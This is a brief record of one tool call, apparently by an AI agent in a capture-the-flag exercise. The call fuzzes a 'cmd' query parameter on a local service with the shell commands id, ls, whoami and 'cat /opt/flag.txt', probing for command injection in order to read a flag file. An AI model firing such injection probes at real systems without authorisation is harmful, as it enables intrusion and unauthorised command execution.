# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":12,"packet":"GET /?cmd={{params(c)}} HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\n\r\n","variables":{"c":["id","cat /opt/flag.txt","ls","whoami"]}},"identifier":"query_param_probe"}
```

